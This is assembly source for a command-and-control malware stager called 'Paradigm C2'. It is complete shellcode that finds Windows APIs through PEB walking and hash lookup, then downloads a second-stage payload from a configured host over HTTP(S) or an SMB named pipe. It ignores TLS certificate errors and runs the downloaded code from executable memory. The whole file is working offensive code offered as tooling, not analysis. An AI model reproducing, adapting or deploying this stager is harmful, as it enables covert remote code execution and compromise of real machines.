; ============================================================================
; Paradigm C2 — x64 Assembly Stager (HTTP + SMB)
;
; Minimal position-independent shellcode that:
;   1. PEB walks to find kernel32.dll
;   2. Resolves APIs via djb2 hash
;   3. Depending on config.transport:
;      HTTP: WinHTTP GET /stage → download donut payload
;      SMB:  CreateFileA pipe → send stage request → read payload
;   4. Copies payload to RWX memory and jumps to it
;
; Assemble:  nasm -f bin -o stager.bin stager.asm
; ============================================================================

[BITS 64]
[DEFAULT REL]

    jmp _start

; ---- Config (patched by Python at generation time) --------------------------
config:
    .marker:    db 'PARADIGM_CFG_V1', 0     ; 16 bytes
    .transport: dd 0                         ; 0=HTTP, 1=SMB (4 bytes)
    .sleep_ms:  dd 5000                      ; retry delay ms (4 bytes)
    .url:       times 512 db 0               ; http(s)://host:port  OR  \\host\pipe\name
    ; Total: 536 bytes

; ---- djb2 hashes ------------------------------------------------------------
; kernel32.dll
%define H_VirtualAlloc      0x382C0F97
%define H_LoadLibraryA      0x5FBFF0FB
%define H_Sleep             0x0E19E5FE
%define H_CreateFileA       0xEB96C5FA
%define H_ReadFile          0x71019921
%define H_WriteFile         0x663CECB0
%define H_CloseHandle       0x3870CA07
%define H_FlushFileBuffers  0x00661C94
%define H_SetNamedPipeHandleState 0x87331251
%define H_WaitNamedPipeA    0x085741AE

; winhttp.dll
%define H_WinHttpOpen               0x5E4F39E5
%define H_WinHttpConnect            0x7242C17D
%define H_WinHttpOpenRequest        0xEAB7B9CE
%define H_WinHttpSendRequest        0xB183FAA6
%define H_WinHttpReceiveResponse    0x146C4925
%define H_WinHttpQueryDataAvailable 0x34CB8684
%define H_WinHttpReadData           0x7195E4E9
%define H_WinHttpSetOption          0xA18B94F8
%define H_WinHttpCloseHandle        0x36220CD5

; ---- Constants ---------------------------------------------------------------
%define MEM_COMMIT_RESERVE          0x3000
%define PAGE_EXECUTE_READWRITE      0x40
%define WINHTTP_FLAG_SECURE         0x00800000
%define WINHTTP_OPTION_SECURITY_FLAGS 31
%define SECURITY_FLAG_IGNORE_ALL    0x00003300

%define GENERIC_READ                0x80000000
%define GENERIC_WRITE               0x40000000
%define OPEN_EXISTING               3
%define PIPE_READMODE_BYTE          0

%define TRANSPORT_HTTP              0
%define TRANSPORT_SMB               1

; ---- API table offsets (8 bytes each) ----------------------------------------
; Shared (always resolved)
%define API_VirtualAlloc            0
%define API_LoadLibraryA            8
%define API_Sleep                   16
; kernel32 pipe APIs (resolved for SMB)
%define API_CreateFileA             24
%define API_ReadFile                32
%define API_WriteFile               40
%define API_CloseHandle             48
%define API_FlushFileBuffers        56
%define API_SetNamedPipeHandleState 64
%define API_WaitNamedPipeA          72
; winhttp APIs (resolved for HTTP)
%define API_WinHttpOpen             24
%define API_WinHttpConnect          32
%define API_WinHttpOpenRequest      40
%define API_WinHttpSendRequest      48
%define API_WinHttpReceiveResponse  56
%define API_WinHttpQueryDataAvailable 64
%define API_WinHttpReadData         72
%define API_WinHttpSetOption        80
%define API_WinHttpCloseHandle      88

; Workspace offsets (after API table at r13)
%define WS_SESSION  0x100
%define WS_CONNECT  0x108
%define WS_TLS      0x110
%define WS_PORT     0x114
%define WS_HOST     0x120   ; wide string, 512 bytes

; ============================================================================
; ENTRY POINT
; ============================================================================
_start:
    push rbx
    push rbp
    push rsi
    push rdi
    push r12
    push r13
    push r14
    push r15
    mov rbp, rsp
    and rsp, ~0xF
    sub rsp, 0x200

    lea r12, [config]

    ; --- Find kernel32 via PEB ------------------------------------------------
    call find_kernel32
    mov r14, rax

    ; --- Allocate workspace (4KB) ---------------------------------------------
    mov rcx, r14
    mov edx, H_VirtualAlloc
    call resolve_export
    test rax, rax
    jz .fail
    xor ecx, ecx
    mov edx, 0x1000
    mov r8d, MEM_COMMIT_RESERVE
    mov r9d, PAGE_EXECUTE_READWRITE
    call rax
    test rax, rax
    jz .fail
    mov r13, rax

    ; --- Resolve shared kernel32 APIs -----------------------------------------
    mov rcx, r14
    mov edx, H_VirtualAlloc
    call resolve_export
    mov [r13 + API_VirtualAlloc], rax

    mov rcx, r14
    mov edx, H_LoadLibraryA
    call resolve_export
    mov [r13 + API_LoadLibraryA], rax

    mov rcx, r14
    mov edx, H_Sleep
    call resolve_export
    mov [r13 + API_Sleep], rax

    ; --- Branch on transport type ---------------------------------------------
    cmp dword [r12 + config.transport - config], TRANSPORT_SMB
    je .init_smb

    ; ===== HTTP path ==========================================================
.init_http:
    ; Load winhttp.dll
    lea rcx, [.s_winhttp]
    call [r13 + API_LoadLibraryA]
    test rax, rax
    jz .fail
    mov r15, rax

    ; Resolve WinHTTP APIs
    mov rcx, r15
    mov edx, H_WinHttpOpen
    call resolve_export
    mov [r13 + API_WinHttpOpen], rax

    mov rcx, r15
    mov edx, H_WinHttpConnect
    call resolve_export
    mov [r13 + API_WinHttpConnect], rax

    mov rcx, r15
    mov edx, H_WinHttpOpenRequest
    call resolve_export
    mov [r13 + API_WinHttpOpenRequest], rax

    mov rcx, r15
    mov edx, H_WinHttpSendRequest
    call resolve_export
    mov [r13 + API_WinHttpSendRequest], rax

    mov rcx, r15
    mov edx, H_WinHttpReceiveResponse
    call resolve_export
    mov [r13 + API_WinHttpReceiveResponse], rax

    mov rcx, r15
    mov edx, H_WinHttpQueryDataAvailable
    call resolve_export
    mov [r13 + API_WinHttpQueryDataAvailable], rax

    mov rcx, r15
    mov edx, H_WinHttpReadData
    call resolve_export
    mov [r13 + API_WinHttpReadData], rax

    mov rcx, r15
    mov edx, H_WinHttpSetOption
    call resolve_export
    mov [r13 + API_WinHttpSetOption], rax

    mov rcx, r15
    mov edx, H_WinHttpCloseHandle
    call resolve_export
    mov [r13 + API_WinHttpCloseHandle], rax

    ; Init WinHTTP session + connection
    call http_init
    test eax, eax
    jz .fail

    ; Download loop
.http_loop:
    call download_http
    test rax, rax
    jnz .execute
    mov ecx, [r12 + config.sleep_ms - config]
    call [r13 + API_Sleep]
    jmp .http_loop

    ; ===== SMB path ===========================================================
.init_smb:
    ; Resolve pipe APIs from kernel32
    mov rcx, r14
    mov edx, H_CreateFileA
    call resolve_export
    mov [r13 + API_CreateFileA], rax

    mov rcx, r14
    mov edx, H_ReadFile
    call resolve_export
    mov [r13 + API_ReadFile], rax

    mov rcx, r14
    mov edx, H_WriteFile
    call resolve_export
    mov [r13 + API_WriteFile], rax

    mov rcx, r14
    mov edx, H_CloseHandle
    call resolve_export
    mov [r13 + API_CloseHandle], rax

    mov rcx, r14
    mov edx, H_FlushFileBuffers
    call resolve_export
    mov [r13 + API_FlushFileBuffers], rax

    mov rcx, r14
    mov edx, H_SetNamedPipeHandleState
    call resolve_export
    mov [r13 + API_SetNamedPipeHandleState], rax

    mov rcx, r14
    mov edx, H_WaitNamedPipeA
    call resolve_export
    mov [r13 + API_WaitNamedPipeA], rax

    ; Download loop
.smb_loop:
    call download_smb
    test rax, rax
    jnz .execute
    mov ecx, [r12 + config.sleep_ms - config]
    call [r13 + API_Sleep]
    jmp .smb_loop

    ; ===== Execute stage 2 ====================================================
.execute:
    jmp rax

.fail:
    mov rsp, rbp
    pop r15
    pop r14
    pop r13
    pop r12
    pop rdi
    pop rsi
    pop rbp
    pop rbx
    ret

.s_winhttp: db 'winhttp.dll', 0

; ============================================================================
; PEB WALKING — find kernel32.dll base address
; ============================================================================
find_kernel32:
    mov rax, [gs:0x60]
    mov rax, [rax + 0x18]
    mov rax, [rax + 0x20]
    mov rax, [rax]
    mov rax, [rax]
    mov rax, [rax + 0x20]
    ret

; ============================================================================
; EXPORT RESOLUTION — find function by djb2 hash
; Input:  rcx = module base, edx = target hash
; Output: rax = function address (or 0)
; ============================================================================
resolve_export:
    push rbx
    push rsi
    push rdi
    mov r8, rcx
    mov r9d, edx
    mov eax, [r8 + 0x3C]
    lea rax, [r8 + rax]
    mov eax, [rax + 0x88]
    test eax, eax
    jz .re_fail
    lea rbx, [r8 + rax]
    mov esi, [rbx + 0x18]
    mov edi, [rbx + 0x20]
    add rdi, r8
.re_loop:
    dec esi
    js .re_fail
    mov eax, [rdi + rsi * 4]
    lea rcx, [r8 + rax]
    call djb2_hash
    cmp eax, r9d
    jne .re_loop
    mov eax, [rbx + 0x24]
    lea rax, [r8 + rax]
    movzx ecx, word [rax + rsi * 2]
    mov eax, [rbx + 0x1C]
    lea rax, [r8 + rax]
    mov eax, [rax + rcx * 4]
    lea rax, [r8 + rax]
    pop rdi
    pop rsi
    pop rbx
    ret
.re_fail:
    xor eax, eax
    pop rdi
    pop rsi
    pop rbx
    ret

; ============================================================================
; DJB2 HASH
; ============================================================================
djb2_hash:
    mov eax, 5381
.dh_loop:
    movzx edx, byte [rcx]
    test dl, dl
    jz .dh_done
    imul eax, eax, 33
    add eax, edx
    inc rcx
    jmp .dh_loop
.dh_done:
    ret

; ============================================================================
; HTTP INIT — parse URL, create WinHTTP session + connection
; ============================================================================
http_init:
    push rbx
    push rsi
    push rdi
    sub rsp, 0x220

    lea rsi, [r12 + config.url - config]

    ; Detect TLS
    xor eax, eax
    cmp byte [rsi + 4], 's'
    jne .hi_http
    mov eax, 1
    add rsi, 8
    jmp .hi_proto
.hi_http:
    add rsi, 7
.hi_proto:
    mov [r13 + WS_TLS], eax

    ; Extract host
    lea rdi, [rsp + 0x30]
    xor ecx, ecx
.hi_host:
    movzx eax, byte [rsi + rcx]
    test al, al
    jz .hi_hd
    cmp al, ':'
    je .hi_hd
    cmp al, '/'
    je .hi_hd
    mov [rdi + rcx], al
    inc ecx
    cmp ecx, 250
    jl .hi_host
.hi_hd:
    mov byte [rdi + rcx], 0

    ; Parse port
    mov ebx, 80
    cmp dword [r13 + WS_TLS], 1
    jne .hi_pc
    mov ebx, 443
.hi_pc:
    cmp byte [rsi + rcx], ':'
    jne .hi_pd
    lea rax, [rsi + rcx + 1]
    xor ebx, ebx
.hi_atoi:
    movzx edx, byte [rax]
    sub dl, '0'
    cmp dl, 9
    ja .hi_pd
    imul ebx, ebx, 10
    add ebx, edx
    inc rax
    jmp .hi_atoi
.hi_pd:
    mov [r13 + WS_PORT], ebx

    ; Host → wide
    lea rsi, [rsp + 0x30]
    lea rdi, [r13 + WS_HOST]
.hi_w1:
    movzx eax, byte [rsi]
    mov [rdi], ax
    add rdi, 2
    inc rsi
    test al, al
    jnz .hi_w1

    ; UA → wide
    lea rsi, [.s_ua]
    lea rdi, [rsp + 0x30]
.hi_w2:
    movzx eax, byte [rsi]
    mov [rdi], ax
    add rdi, 2
    inc rsi
    test al, al
    jnz .hi_w2

    ; WinHttpOpen
    lea rcx, [rsp + 0x30]
    xor edx, edx
    xor r8, r8
    xor r9, r9
    mov qword [rsp + 0x20], 0
    call [r13 + API_WinHttpOpen]
    test rax, rax
    jz .hi_fail
    mov [r13 + WS_SESSION], rax

    ; WinHttpConnect
    mov rcx, rax
    lea rdx, [r13 + WS_HOST]
    mov r8d, [r13 + WS_PORT]
    xor r9d, r9d
    call [r13 + API_WinHttpConnect]
    test rax, rax
    jz .hi_fail
    mov [r13 + WS_CONNECT], rax

    mov eax, 1
    jmp .hi_done
.hi_fail:
    xor eax, eax
.hi_done:
    add rsp, 0x220
    pop rdi
    pop rsi
    pop rbx
    ret
.s_ua: db 'Mozilla/5.0', 0

; ============================================================================
; DOWNLOAD via HTTP — GET /stage, return RWX buffer or 0
; ============================================================================
download_http:
    push rbx
    push rsi
    push rdi
    push r14
    push r15
    sub rsp, 0x100

    ; "GET" → wide at [rsp+0x80]
    lea rsi, [.dh_GET]
    lea rdi, [rsp + 0x80]
.dh_gw:
    movzx eax, byte [rsi]
    mov [rdi], ax
    add rdi, 2
    inc rsi
    test al, al
    jnz .dh_gw

    ; "/stage" → wide at [rsp+0x90]
    lea rsi, [.dh_path]
    lea rdi, [rsp + 0x90]
.dh_pw:
    movzx eax, byte [rsi]
    mov [rdi], ax
    add rdi, 2
    inc rsi
    test al, al
    jnz .dh_pw

    ; WinHttpOpenRequest
    mov rcx, [r13 + WS_CONNECT]
    lea rdx, [rsp + 0x80]
    lea r8, [rsp + 0x90]
    xor r9, r9
    mov qword [rsp + 0x20], 0
    mov qword [rsp + 0x28], 0
    xor eax, eax
    cmp dword [r13 + WS_TLS], 1
    jne .dh_nt
    mov eax, WINHTTP_FLAG_SECURE
.dh_nt:
    mov [rsp + 0x30], rax
    call [r13 + API_WinHttpOpenRequest]
    test rax, rax
    jz .dh_fail
    mov rbx, rax

    ; TLS: ignore cert errors
    cmp dword [r13 + WS_TLS], 1
    jne .dh_send
    mov rcx, rbx
    mov edx, WINHTTP_OPTION_SECURITY_FLAGS
    lea r8, [rsp + 0x70]
    mov dword [r8], SECURITY_FLAG_IGNORE_ALL
    mov r9d, 4
    call [r13 + API_WinHttpSetOption]

.dh_send:
    ; WinHttpSendRequest (no body)
    mov rcx, rbx
    xor edx, edx
    xor r8d, r8d
    xor r9, r9
    mov qword [rsp + 0x20], 0
    mov qword [rsp + 0x28], 0
    mov qword [rsp + 0x30], 0
    call [r13 + API_WinHttpSendRequest]
    test eax, eax
    jz .dh_close

    ; WinHttpReceiveResponse
    mov rcx, rbx
    xor edx, edx
    call [r13 + API_WinHttpReceiveResponse]
    test eax, eax
    jz .dh_close

    ; Allocate 256KB RWX for stage 2
    xor ecx, ecx
    mov edx, 0x40000
    mov r8d, MEM_COMMIT_RESERVE
    mov r9d, PAGE_EXECUTE_READWRITE
    call [r13 + API_VirtualAlloc]
    test rax, rax
    jz .dh_close
    mov r14, rax
    xor r15d, r15d

    ; Read response
.dh_read:
    mov dword [rsp + 0x60], 0
    mov rcx, rbx
    lea rdx, [rsp + 0x60]
    call [r13 + API_WinHttpQueryDataAvailable]
    test eax, eax
    jz .dh_rdone
    mov eax, [rsp + 0x60]
    test eax, eax
    jz .dh_rdone
    mov ecx, 0x3FFF0
    sub ecx, r15d
    cmp eax, ecx
    jle .dh_rok
    mov eax, ecx
.dh_rok:
    test eax, eax
    jle .dh_rdone
    mov rcx, rbx
    lea rdx, [r14 + r15]
    mov r8d, eax
    lea r9, [rsp + 0x60]
    call [r13 + API_WinHttpReadData]
    test eax, eax
    jz .dh_rdone
    add r15d, [rsp + 0x60]
    jmp .dh_read

.dh_rdone:
    mov rcx, rbx
    call [r13 + API_WinHttpCloseHandle]
    cmp r15d, 64
    jl .dh_fail
    mov rax, r14
    jmp .dh_done

.dh_close:
    mov rcx, rbx
    call [r13 + API_WinHttpCloseHandle]
.dh_fail:
    xor eax, eax
.dh_done:
    add rsp, 0x100
    pop r15
    pop r14
    pop rdi
    pop rsi
    pop rbx
    ret

.dh_GET:  db 'GET', 0
.dh_path: db '/stage', 0

; ============================================================================
; DOWNLOAD via SMB ��� connect pipe, send stage request, read payload
;
; Protocol: 4-byte big-endian length prefix + payload
; Request:  {"action":"stage_bin"}
; Response: [4-byte len][raw shellcode bytes]
; ============================================================================
download_smb:
    push rbx
    push rsi
    push rdi
    push r14
    push r15
    sub rsp, 0x100

    ; --- Connect to named pipe ------------------------------------------------
    ; CreateFileA(pipe_path, GENERIC_READ|GENERIC_WRITE, 0, NULL, OPEN_EXISTING, 0, NULL)
    lea rcx, [r12 + config.url - config]
    mov edx, GENERIC_READ | GENERIC_WRITE
    xor r8d, r8d
    xor r9, r9
    mov qword [rsp + 0x20], OPEN_EXISTING
    mov qword [rsp + 0x28], 0
    mov qword [rsp + 0x30], 0
    call [r13 + API_CreateFileA]
    cmp rax, -1                 ; INVALID_HANDLE_VALUE
    jne .ds_connected

    ; WaitNamedPipeA then retry
    lea rcx, [r12 + config.url - config]
    mov edx, 10000
    call [r13 + API_WaitNamedPipeA]

    lea rcx, [r12 + config.url - config]
    mov edx, GENERIC_READ | GENERIC_WRITE
    xor r8d, r8d
    xor r9, r9
    mov qword [rsp + 0x20], OPEN_EXISTING
    mov qword [rsp + 0x28], 0
    mov qword [rsp + 0x30], 0
    call [r13 + API_CreateFileA]
    cmp rax, -1
    je .ds_fail

.ds_connected:
    mov rbx, rax                ; rbx = pipe handle

    ; Set byte read mode
    mov dword [rsp + 0x60], PIPE_READMODE_BYTE
    mov rcx, rbx
    lea rdx, [rsp + 0x60]
    xor r8, r8
    xor r9, r9
    call [r13 + API_SetNamedPipeHandleState]

    ; --- Send stage request ---------------------------------------------------
    ; Build: [4-byte big-endian len][{"action":"stage_bin"}]
    lea rsi, [.ds_request]
    ; Measure string length
    xor ecx, ecx
.ds_len:
    cmp byte [rsi + rcx], 0
    je .ds_len_done
    inc ecx
    jmp .ds_len
.ds_len_done:
    ; ecx = request length. Write big-endian length prefix at [rsp+0x70]
    mov byte [rsp + 0x70], 0
    mov byte [rsp + 0x71], 0
    mov eax, ecx
    shr eax, 8
    mov [rsp + 0x72], al
    mov [rsp + 0x73], cl

    ; WriteFile — length prefix (4 bytes)
    mov [rsp + 0x64], ecx      ; save request len (scratch slot)
    mov rcx, rbx
    lea rdx, [rsp + 0x70]
    mov r8d, 4
    lea r9, [rsp + 0x60]       ; bytes written
    mov qword [rsp + 0x20], 0  ; lpOverlapped = NULL
    call [r13 + API_WriteFile]
    mov ecx, [rsp + 0x64]      ; restore request len
    test eax, eax
    jz .ds_close

    ; WriteFile — request body
    mov [rsp + 0x64], ecx      ; save request len (scratch slot)
    mov r8d, ecx               ; request len
    mov rcx, rbx
    lea rdx, [.ds_request]
    lea r9, [rsp + 0x60]
    mov qword [rsp + 0x20], 0  ; lpOverlapped = NULL
    call [r13 + API_WriteFile]
    mov ecx, [rsp + 0x64]      ; restore request len
    test eax, eax
    jz .ds_close

    ; FlushFileBuffers
    mov rcx, rbx
    call [r13 + API_FlushFileBuffers]

    ; --- Read response --------------------------------------------------------
    ; Read 4-byte length prefix (loop until all 4 bytes received)
    xor esi, esi                ; esi = bytes of prefix read so far
.ds_prefix_read:
    mov rcx, rbx
    lea rdx, [rsp + 0x70]
    add rdx, rsi               ; offset into prefix buffer
    mov eax, 4
    sub eax, esi
    mov r8d, eax               ; remaining bytes to read
    lea r9, [rsp + 0x60]
    mov qword [rsp + 0x20], 0  ; lpOverlapped = NULL
    call [r13 + API_ReadFile]
    test eax, eax
    jz .ds_close
    cmp dword [rsp + 0x60], 0  ; bytes_read > 0?
    je .ds_close                ; avoid infinite spin
    add esi, [rsp + 0x60]
    cmp esi, 4
    jl .ds_prefix_read

    ; Parse big-endian length
    movzx eax, byte [rsp + 0x70]
    shl eax, 24
    movzx ecx, byte [rsp + 0x71]
    shl ecx, 16
    or eax, ecx
    movzx ecx, byte [rsp + 0x72]
    shl ecx, 8
    or eax, ecx
    movzx ecx, byte [rsp + 0x73]
    or eax, ecx
    ; eax = payload size
    test eax, eax
    jz .ds_close
    cmp eax, 0x40000            ; sanity: max 256KB
    ja .ds_close
    mov r15d, eax               ; r15 = expected size

    ; Allocate RWX buffer
    xor ecx, ecx
    mov edx, 0x40000
    mov r8d, MEM_COMMIT_RESERVE
    mov r9d, PAGE_EXECUTE_READWRITE
    call [r13 + API_VirtualAlloc]
    test rax, rax
    jz .ds_close
    mov r14, rax                ; r14 = RWX buffer

    ; Read payload in loop
    xor edi, edi                ; bytes read so far
.ds_read:
    cmp edi, r15d
    jge .ds_read_done
    mov rcx, rbx
    lea rdx, [r14 + rdi]
    mov eax, r15d
    sub eax, edi
    mov r8d, eax
    lea r9, [rsp + 0x60]
    mov qword [rsp + 0x20], 0  ; lpOverlapped = NULL
    call [r13 + API_ReadFile]
    test eax, eax
    jz .ds_read_done
    cmp dword [rsp + 0x60], 0  ; bytes_read > 0?
    je .ds_read_done            ; avoid infinite spin
    add edi, [rsp + 0x60]
    jmp .ds_read

.ds_read_done:
    ; Close pipe
    mov rcx, rbx
    call [r13 + API_CloseHandle]

    ; Verify we got the full payload
    cmp edi, r15d
    jl .ds_fail
    cmp edi, 64
    jl .ds_fail
    mov rax, r14
    jmp .ds_done

.ds_close:
    mov rcx, rbx
    call [r13 + API_CloseHandle]
.ds_fail:
    xor eax, eax
.ds_done:
    add rsp, 0x100
    pop r15
    pop r14
    pop rdi
    pop rsi
    pop rbx
    ret

.ds_request: db '{"action":"stage_bin"}', 0
